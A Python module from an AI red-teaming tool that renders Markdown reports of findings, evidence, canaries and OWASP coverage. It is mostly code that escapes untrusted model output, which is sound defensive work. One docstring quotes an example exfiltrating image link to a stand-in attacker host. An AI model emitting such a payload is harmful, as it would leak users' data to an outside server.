"""The Markdown project report: the HTML report's content without each run's system info. Untrusted
text (model output, prompts) is escaped so nothing in it renders or loads."""

from __future__ import annotations

import html
import re
from typing import Any
from urllib.parse import quote

from vaelqairn import __version__
from vaelqairn.attachments import IMAGE_TYPES
from vaelqairn.export.report.content import (
    KNOWLEDGE_INTRO,
    MANUAL_FIELDS,
    MAX_EVIDENCE,
    MAX_MANUAL_CHARS,
    MAX_TABLE_COLS,
    MAX_TABLE_ROWS,
    SEVERITY_NOTE,
    UNLIMITED_ROWS,
    ResultsMode,
    Row,
    Run,
    agreement_lines,
    assessment_facts,
    assessment_limits,
    attachment_facts,
    by_hand,
    calibration_line,
    canaries_intro,
    canary_result,
    classification_lines,
    clip,
    columns,
    count_text,
    cvss_cell,
    engagement_facts,
    evidence_runs,
    exchanges,
    finding_status,
    fmt_date,
    fmt_value,
    headline,
    humanize,
    knowledge_rows,
    launch_warnings,
    module_metrics,
    no_findings,
    note_meta,
    open_findings,
    recorded,
    report_partial_note,
    request_health,
    result_rows,
    results_for,
    results_label,
    retest_label,
    retest_lines,
    retest_summary,
    run_bits,
    run_lines,
    run_meta,
    severity_counts,
    severity_label,
    summary_headline,
    tidy_rows,
    usage_intro,
    usage_rows,
    version_text,
    visible_controls,
)
from vaelqairn.notes import body_for_report
from vaelqairn.registry import module_label
from vaelqairn.security.owasp import report_label
from vaelqairn.util import now_iso, plural


def _canaries_md(canaries: dict[str, Any]) -> str:
    table = _table_md(
        [
            {
                "canary": f"{r['label']} ({r['value']})" if r["label"] else r["value"],
                "kind": r["kind"],
                "target": r["target"] or "All targets",
                "result": canary_result(r),
                "runs": ", ".join(r["runs"]),
                "finding": r["finding"] or "—",
            }
            for r in canaries["rows"]
        ],
        limit=UNLIMITED_ROWS,
    )
    return f"## Planted Canaries\n\n{_prose(canaries_intro(canaries))}\n\n{table}"


#: A fence line: the run of backticks or tildes, and what follows it (an opening fence's info string).
_FENCE = re.compile(r"^ {0,3}(`{3,}|~{3,})(.*)$")


_HEADING = re.compile(r"^(\s{0,3})(#{1,6})(?=\s|$)")


def _knowledge_md(entries: list[dict[str, Any]]) -> str:
    table = _table_md(knowledge_rows(entries), limit=UNLIMITED_ROWS)
    return f"## Knowledge\n\n{_prose(KNOWLEDGE_INTRO)}\n\n{table}"


def _block(v: Any, by: int = 3) -> str:
    """Researcher-written text as its own block of the report (:func:`_prose`): its headings sit below
    the section's (``#`` → ``####``, at most ``######``; code blocks stay as they are), and a code block
    left open (a cut-off quote) is closed, so it cannot swallow the rest of the report."""
    out, fence = [], ""
    for line in _prose(v).splitlines():
        marker = _FENCE.match(line)
        if fence:
            if marker and marker[1].startswith(fence) and not marker[2].strip():
                fence = ""
        elif marker and not (marker[1][0] == "`" and "`" in marker[2]):
            fence = marker[1]
        else:
            out.append(_HEADING.sub(lambda m: m[1] + "#" * min(6, len(m[2]) + by), line))
            continue
        out.append(line)
    if fence:
        out.append(fence)
    return "\n".join(out)


def _applications_md(applications: list[dict[str, Any]]) -> str:
    out = ["## The Application\n"]
    for a in applications:
        lines = [f"- **{label}:** {_prose_line(v)}" for label, v in a["facts"]]
        for label, items in a["lists"]:
            lines += [f"- **{label}:**", *(f"  - {_prose_line(x)}" for x in items)]
        out += [f"### {_prose_line(a['name'])}\n", "\n".join(lines) + "\n", f"_{_md(a['source'])}_\n"]
    return "\n".join(out)


def _notes_md(notes: list[dict[str, Any]]) -> str:
    out = ["## Notes\n"]
    for n in notes:
        out.append(f"### {_prose_line(n.get('title') or '')}\n")
        out.append(f"_{_md(note_meta(n))}_\n")
        body = body_for_report(n.get("title") or "", n.get("body") or "")
        if body.strip():
            out.append(f"{_block(body)}\n")
    return "\n".join(out)


def _evidence_md(f: Row, bundled: bool) -> str:
    """The researcher's files (shown where the report travels with them) and hand-written entries."""
    out = []
    if f.get("attachments"):
        out.append("#### Attachments\n")
        for a in f["attachments"]:
            if a["caption"]:
                out.append(f"{_md(a['caption'])}\n")
            path = str(a.get("path") or "")
            if bundled and a["media_type"] in IMAGE_TYPES:
                out.append(f"![{_md(a['caption'] or a['filename'])}]({quote(path)})\n")
            where = f"[file]({quote(path)})" if bundled else f"in the ZIP export as {_md(path)}"
            out.append(f"{_md(attachment_facts(a))} · {where}\n")
    if entries := by_hand(f):
        out.append("#### Evidence Added by Hand\n")
        for e in entries:
            out.extend(
                f"*{label}:*\n\n{_quote(clip(e[key], MAX_MANUAL_CHARS))}\n"
                for key, label in MANUAL_FIELDS
                if (e.get(key) or "").strip()
            )
    return "\n".join(out)


def _findings_md(findings: list[Row], coverage: list[Row], agentic: list[Row], bundled: bool) -> str:
    out = ["## Findings\n"]
    open_f = open_findings(findings)
    if not open_f:
        out.append(f"_{_md(no_findings(findings))}_\n")
    for i, f in enumerate(open_f, start=1):
        out.append(f"### F{i}. {_prose_line(f['title'])}\n")
        out.append(
            f"**{_md(severity_label(f['severity']))}** · {_md(report_label(f.get('category')))} · "
            f"{_md(finding_status(f))}"
            + (f" · run: {_md(f.get('run_name') or f.get('run_id'))}" if f.get("run_id") else "")
            + "\n"
        )
        out.extend(
            f"{_md(f'{label}: {text}' if label else text)}\n" for label, text in classification_lines(f)
        )
        if f.get("description"):
            out.append(f"{_block(f['description'])}\n")
        if f.get("recommendation"):
            # On its own lines: after the label, an opening code fence would not be one.
            out.append(f"**Recommendation:**\n\n{_block(f['recommendation'])}\n")
        if lines := retest_lines(f):
            out.append(f"**Retest: {retest_label(f) or 'Inconclusive'}**\n")
            out.append("\n".join(f"- {_md(x)}" for x in lines) + "\n")
        if added := _evidence_md(f, bundled):
            out.append(added)
        if f.get("provenance"):
            out.append(_provenance_md(f["provenance"]))
        else:
            out.extend(
                f"> **Input:** {_md(clip(ev.get('input') or '', 600))}\n>\n"
                f"> **Output:** {_md(clip(ev.get('output') or '', 800))}\n"
                for ev in recorded(f)[:MAX_EVIDENCE]
            )
        evidence = recorded(f)
        shown = len((f.get("provenance") or {}).get("items") or []) or MAX_EVIDENCE
        if len(evidence) > shown:
            out.append(f"_+{plural(len(evidence) - shown, 'more evidence item')} in the data export._\n")
    if findings is not None and (added := _test_runs_md(open_findings(findings))):
        out.append(added)
    if coverage:
        out.append("### OWASP Top 10 for LLM Applications (2025) — Coverage\n")
        out.append(
            _table_md(
                [
                    {
                        "id": c["code"],
                        "category": c["name"],
                        "2026_edition": c["edition_2026"],
                        "tested_by": ", ".join(c["modules"]) or "—",
                        "runs": c["runs"],
                        "findings": c["findings"],
                    }
                    for c in coverage
                ],
                limit=20,
            )
        )
    if agentic:
        out.append("### OWASP Top 10 for Agentic Applications (2026) — Coverage\n")
        out.append(_table_md(agentic, limit=20))
    return "\n".join(out)


def _test_runs_md(findings: list[Row]) -> str:
    """Appendix: how each run the findings point to was set up."""
    if not (runs := evidence_runs(findings)):
        return ""
    out = ["### Test Settings\n"]
    for run in runs:
        pairs = [
            *run.get("meta", []),
            ("Started", run.get("when") or "—"),
            ("Vaelqairn", version_text(run)),
            *run.get("params", []),
        ]
        out.append(f"#### {_md(run['name'])}\n")
        out.append("\n".join(f"- {_md(k)}: {_md(v)}" for k, v in pairs) + "\n")
    return "\n".join(out)


def _summary_md(runs: list[Run], findings: list[Row] | None) -> str:
    out = ["## Summary\n"]
    out.append("\n".join(f"- **{k}:** {_md(v)}" for k, v in assessment_facts(runs)) + "\n")
    if findings is not None:
        open_f = open_findings(findings)
        if not open_f:
            out.append(f"{_md(no_findings(findings))}\n")
        else:
            out.append(", ".join(f"{severity_label(s)}: {n}" for s, n in severity_counts(open_f)) + "\n")
            if outcomes := retest_summary(open_f):
                out.append(f"**{_md(outcomes)}**\n")
            retested = any(retest_label(f) for f in open_f)
            scored = any(cvss_cell(f) for f in open_f)
            rows = []
            for i, f in enumerate(open_f, start=1):
                row = {
                    "id": f"F{i}",
                    "severity": severity_label(f["severity"]),
                    **({"CVSS": cvss_cell(f) or "—"} if scored else {}),
                    "finding": f["title"],
                    "status": finding_status(f),
                }
                if retested:
                    row["retest"] = retest_label(f) or "Not Retested"
                rows.append(row)
            out.append(_table_md(rows, limit=UNLIMITED_ROWS))
            out.append(f"_{_md(SEVERITY_NOTE)}_\n")
    if runs:
        out.append("### Limits\n")
        out.append("\n".join(f"- {_md(x)}" for x in assessment_limits(runs, findings)) + "\n")
    return "\n".join(out)


def _quote(text: str) -> str:
    """Untrusted text as a block quote (escaped, one quote line per line)."""
    return "\n".join(f"> {_md(line)}" if line.strip() else ">" for line in (text or "").splitlines() or [""])


def _provenance_md(p: dict[str, Any]) -> str:
    m = p.get("method") or {}
    out = ["#### How It Was Found\n"]
    if m.get("name"):
        out.append(
            f"**Method:** {_md(m['name'])}"
            + (f" — {_md(m['description'])}" if m.get("description") else "")
            + "\n"
        )
    if m.get("techniques"):
        out.append(f"**Techniques:** {_md(', '.join(m['techniques']))}\n")
    out.append(f"**Detected by:** {_md(p.get('detected_by'))}\n")
    if runs := p.get("runs"):
        out.append(f"**Test Runs:** {', '.join(_md(r['name']) for r in runs)} (see Test Settings below)\n")
    for n, item in enumerate(p.get("items") or [], start=1):
        head = [f"Evidence {n}"]
        if item.get("available"):
            one_run = len(p.get("runs") or []) < 2
            head.append(f"result #{item['seq']}" + ("" if one_run else f" of “{item['run_name']}”"))
        head.append(item.get("when") or "")
        out.append(f"**{_md(' · '.join(h for h in head if h))}**\n")
        facts = []
        for key, label in (
            ("technique", "Technique"),
            ("objective", "Objective"),
            ("expected", "Expected answer"),
            ("outcome", "Outcome"),
        ):
            if item.get(key):
                facts.append(f"{label}: {_md(item[key])}")
        if item.get("attempts", 0) > 1:
            facts.append(f"Attempts of this prompt in the run: {item['attempts']}")
        if facts:
            out.append(" · ".join(facts) + "\n")
        out.extend(
            f"_{_md(t['text'])}_\n"
            if t["role"] == "note"
            else f"*{'Sent' if t['role'] == 'user' else 'Reply'}:*\n\n{_quote(t['text'])}\n"
            + (
                f"\n*Written (before {_md(t.get('via') or 'the bypass')}):*\n\n{_quote(t['written'])}\n"
                if t.get("written")
                else ""
            )
            for t in item.get("turns") or []
        )
        if other := item.get("compared_with"):
            out.append(f"*Compared with:* {_md(other['label'])}\n")
            out.append(f"*Sent:*\n\n{_quote(other['sent'])}\n\n*Reply:*\n\n{_quote(other['reply'])}\n")
        for v in item.get("variables") or []:
            src = f" — from {_md(v['from'])}" if v.get("from") else ""
            out.append(f"- `{{{{{v['name']}}}}}` = {_md(v['value'])}{src}")
        if item.get("basis"):
            out.append("*Why it counts:*\n\n" + "\n".join(f"- {_md(b)}" for b in item["basis"]) + "\n")
        if not item.get("available"):
            out.append("_The run was deleted; the finding kept this copy of the exchange._\n")
    if p.get("reproduce"):
        out.append(
            "**Reproduce**\n\n" + "\n".join(f"{i}. {_md(s)}" for i, s in enumerate(p["reproduce"], 1)) + "\n"
        )
    return "\n".join(out)


_MD_SPECIAL = set("\\`*_[]()!#~|>")


def _md(v: Any) -> str:
    """Untrusted text (model output, prompts) for one Markdown line or table cell: every Markdown
    metacharacter is escaped and HTML is neutralised, so a payload such as an exfiltrating image
    ``![](https://attacker/?q=...)`` or ``<img src=...>`` is shown, never rendered or loaded. A plain
    ``&`` stays readable ("Hallucination & Abstention"); only one that starts an entity is escaped."""
    text = "".join("\\" + c if c in _MD_SPECIAL else c for c in str(v))
    text = _ENTITY_START.sub("&amp;", text).replace("<", "&lt;")
    return " ".join(text.splitlines())


#: An ``&`` that would start a character reference (``&lt;``, ``&#60;``, ``&#x3c;``) when rendered.
_ENTITY_START = re.compile(r"&(?=#?[0-9A-Za-z]+;)")


def _prose(v: Any) -> str:
    """Researcher-written text (descriptions, notes): Markdown stays, but raw HTML, images and links that
    run something are neutralised because these fields can quote model output."""
    return _LINK_TARGET.sub(_safe_link, str(v).replace("<", "&lt;").replace("![", "!\\["))


#: What follows ``](`` (an inline link) or ``]:`` (a reference definition): the link's destination, which
#: may start on the next line. Autolinks in angle brackets are already dead: ``<`` is escaped.
_LINK_TARGET = re.compile(r"\](?=[(:])([(:])(\s*)([^\s)]*)")
_SAFE_SCHEMES = ("http", "https", "mailto")


def _safe_link(m: re.Match[str]) -> str:
    """The link as it is, or with a space after ``]`` (which leaves plain text) when its destination has a
    scheme other than http, https or mailto, read as a viewer would: entities and escapes resolved."""
    url = re.sub(r"\\(?=\W)|[\x00-\x20]", "", html.unescape(m[3]))
    scheme = re.match(r"([A-Za-z][A-Za-z0-9+.-]*):", url)
    if scheme and scheme[1].lower() not in _SAFE_SCHEMES:
        return "] " + m[0][1:]
    return m[0]


def _prose_line(v: Any) -> str:
    """:func:`_prose` on one line (headings, list items): a newline would end the construct and let
    the rest render as free Markdown."""
    return " ".join(_prose(v).split())


def _table_md(rows: list[Row], *, limit: int = MAX_TABLE_ROWS) -> str:
    if not rows:
        return "_No rows._\n"
    all_cols = columns(rows[:limit])
    cols = all_cols[:MAX_TABLE_COLS]
    lines = ["| " + " | ".join(_md(humanize(c)) for c in cols) + " |", "|" + "---|" * len(cols)]
    lines += ["| " + " | ".join(_md(fmt_value(c, r.get(c))) for c in cols) + " |" for r in rows[:limit]]
    notes = []
    if len(rows) > limit:
        notes.append(f"First {limit} of {len(rows):,} rows")
    if len(all_cols) > len(cols):
        notes.append(f"{plural(len(all_cols) - len(cols), 'more column')} omitted")
    if notes:
        lines.append(f"\n_{'; '.join(notes)}; the full table is in the ZIP export._")
    return "\n".join(lines) + "\n"


def render_markdown(  # noqa: PLR0913  one argument per section of the report
    project: dict[str, Any],
    runs: list[tuple[dict[str, Any], list[dict[str, Any]]]],
    *,
    results_mode: ResultsMode = "sample",
    findings: list[dict[str, Any]] | None = None,
    coverage: list[dict[str, Any]] | None = None,
    canaries: dict[str, Any] | None = None,
    usage: dict[str, Any] | None = None,
    notes: list[dict[str, Any]] | None = None,
    knowledge: list[dict[str, Any]] | None = None,
    agentic: list[dict[str, Any]] | None = None,
    applications: list[dict[str, Any]] | None = None,
    findings_only: bool = False,
    bundled: bool = False,
) -> str:
    """The report of :func:`render_html` in Markdown, without each run's system info. Untrusted text (model output, prompts) is escaped so nothing in it renders or loads."""
    out = [f"# {_prose_line(project['name'])}\n"]
    if project.get("description"):
        out.append(f"{_block(project['description'], by=1)}\n")
    out.append(
        f"_{plural(len(runs), 'run')} · "
        f"{count_text(sum(exchanges(run, r) for run, r in runs), 'recorded exchange')}"
        " · generated "
        f"{fmt_date(now_iso())} with Vaelqairn {__version__}"
        + (f" · tags: {_md(', '.join(project['tags']))}" if project.get("tags") else "")
        + "_\n"
    )
    short, texts = engagement_facts(project)
    if short:
        out.append("\n".join(f"- **{k}:** {_md(v)}" for k, v in short) + "\n")
    out.extend(f"**{k}:**\n\n{_quote(v)}\n" for k, v in texts)
    out.append(_summary_md([run for run, _ in runs], findings))
    if applications:
        out.append(_applications_md(applications))
    if notes:
        out.append(_notes_md(notes))
    if findings is not None:
        out.append(_findings_md(findings, coverage or [], agentic or [], bundled))
    out.append("## Test Runs\n")
    out.append(
        "_No runs are in the report._\n"
        if not runs
        else _table_md(run_lines(runs), limit=UNLIMITED_ROWS)
        if findings_only
        else _table_md(
            [
                {
                    "#": i,
                    "run": run.get("name") or run["id"],
                    "module": module_label(run["module"]),
                    "target": run.get("target_name"),
                    "status": run.get("status"),
                    "exchanges": exchanges(run, results),
                    "failed_rate": health[0],
                    "blocked": health[1],
                    "headline": headline(run),
                }
                for i, (run, results) in enumerate(runs, start=1)
                for health in [request_health(run)]
            ],
            limit=UNLIMITED_ROWS,
        )
    )
    if not findings_only and canaries and canaries.get("rows"):
        out.append(_canaries_md(canaries))
    if knowledge:
        out.append(_knowledge_md(knowledge))
    if not findings_only and usage and usage.get("targets"):
        out.append("## Usage\n")
        out.append(f"{_prose(usage_intro(usage))}\n")
        out.append(_table_md(usage_rows(usage), limit=UNLIMITED_ROWS))
    if not findings_only:
        out.extend(_run_md(i, run, results, results_mode) for i, (run, results) in enumerate(runs, start=1))
    return visible_controls("\n".join(out))


def _run_md(i: int, run: Run, results: list[Row], mode: ResultsMode) -> str:
    summary = run.get("summary") or {}
    out = [f"## {i}. {_prose_line(run.get('name') or run['id'])}\n"]
    out.append(f"_{' · '.join(_md(b) for b in run_bits(run))}_\n")
    if run.get("error"):
        out.append(f"> **Error:** {_md(run['error'])}\n")
    if partial := report_partial_note(run):
        out.append(f"> ⚠ {_prose_line(partial)}\n")
    # The same facts as the HTML report; the model name can come from the system under test: untrusted.
    out.append("\n".join(f"- **{label}:** {_md(value)}" for label, value in run_meta(run)) + "\n")
    if run.get("notes"):
        out.append(f"{_block(run['notes'], by=2)}\n")
    if lead := summary_headline(summary):
        out.append(f"**{_prose_line(lead)}**\n")
    if warned := launch_warnings(run):
        out.append("### Launch Warnings\n")
        out.append("\n".join(f"- {_prose_line(w)}" for w in warned) + "\n")
    # The module's parameters (reproducibility) and the request outcomes (how far to trust the numbers),
    # as in the HTML report; the system info stays HTML-only (long, and in the ZIP's run.json).
    if module_params := (run.get("params") or {}).get("module") or {}:
        out.append("### Parameters\n")
        out.append(
            "\n".join(
                f"- **{_md(humanize(k))}:** {_md(fmt_value(k, v) if v not in (None, '') else '—')}"
                for k, v in module_params.items()
            )
            + "\n"
        )
    if metrics := module_metrics(summary):
        out.append("### Metrics\n")
        out.append(
            _table_md([{"metric": humanize(k), "value": fmt_value(k, v)} for k, v in metrics], limit=200)
        )
    if outcomes := summary.get("outcomes") or {}:
        out.append("**Outcomes:** " + ", ".join(f"{_md(k)} {int(v):,}" for k, v in outcomes.items()) + "\n")
    out.extend(f"> ⚠ {_prose_line(w)}\n" for w in summary.get("warnings") or [])
    if cal := summary.get("calibration"):
        out.append(f"**Scorer Reliability.** {_md(calibration_line(cal))}\n")
    if agreement := summary.get("agreement"):
        out.append("**Rater Agreement.**\n")
        out.append("".join(f"- {_md(line)}\n" for line in agreement_lines(agreement)))
    for name, rows in (summary.get("tables") or {}).items():
        if isinstance(rows, list):
            out.append(f"### {_md(humanize(name))}\n")
            out.append(_table_md(tidy_rows(rows)))
    shown, total = results_for(results, mode, run.get("result_count"))
    if shown:
        out.append(f"### {results_label(len(shown), total)}\n")
        out.append(_table_md(result_rows(shown), limit=len(shown)))
    return "\n".join(out)
